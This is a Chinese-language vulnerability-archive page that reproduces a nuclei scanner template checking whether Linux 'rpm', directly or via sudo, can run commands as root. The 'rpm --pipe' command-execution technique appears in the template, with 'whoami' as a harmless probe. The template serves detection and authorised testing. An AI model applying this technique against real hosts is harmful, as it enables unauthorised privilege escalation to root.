---
title: 'privesc-rpm: rpm - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: privesc
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-rpm.yaml
biupoc_url: https://poc.biu.life/ti/0EzfMVBAaqYZqXYfHeA6DVFKj8UPgYICRGMswQTRY72EMbZkcs5U_2cwGsDPnZgLucr5I8fjxI86bld2
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-rpm.yaml
- https://github.com/rohanssrao/silverblue-privesc
- https://www.sentinelone.com/vulnerability-database/cve-2021-35937/
- https://www.sentinelone.com/vulnerability-database/cve-2021-35939/
- https://blog.ikuamike.io/posts/2021/package_managers_privesc/
- https://medium.com/@klockw3rk/privilege-escalation-how-to-build-rpm-payloads-in-kali-linux-3a61ef61e8b2
- https://mygit.osfipin.com/release/139076779
---

# privesc-rpm: rpm - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0EzfMVBAaqYZqXYfHeA6DVFKj8UPgYICRGMswQTRY72EMbZkcs5U_2cwGsDPnZgLucr5I8fjxI86bld2) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：privesc
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

rpm stands for "Red Hat Package Manager." It is a command-line package management utility used in Red Hat-based Linux distributions to install, update, and manage software packages. rpm is also used to query package information, verify package integrity, and perform various administrative tasks related to software packages.

## PoC

```yaml
id: privesc-rpm

info:
  name: rpm - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    rpm stands for "Red Hat Package Manager." It is a command-line package management utility used in Red Hat-based Linux distributions to install, update, and manage software packages. rpm is also used to query package information, verify package integrity, and perform various administrative tasks related to software packages.
  reference:
    - https://gtfobins.github.io/gtfobins/rpm/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,rpm,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      rpm --pipe 'whoami 0<&1'

  - engine:
      - sh
      - bash
    source: |
      sudo rpm --pipe 'whoami 0<&1'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 490a00463044022017e55a97a102e31d3c368548c5470030e1d48a6bc50bffbb2a30141ce8e5fb8a022026fa821e05227ddd3c97626c77ccfe2253d0b95e49d78478ebb6c91a9445e70f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-rpm-rpm-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-rpm-rpm-privilege-escalation.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-rpm.yaml
- https://github.com/rohanssrao/silverblue-privesc
- https://www.sentinelone.com/vulnerability-database/cve-2021-35937/
- https://www.sentinelone.com/vulnerability-database/cve-2021-35939/
- https://blog.ikuamike.io/posts/2021/package_managers_privesc/
- https://medium.com/@klockw3rk/privilege-escalation-how-to-build-rpm-payloads-in-kali-linux-3a61ef61e8b2
- https://mygit.osfipin.com/release/139076779
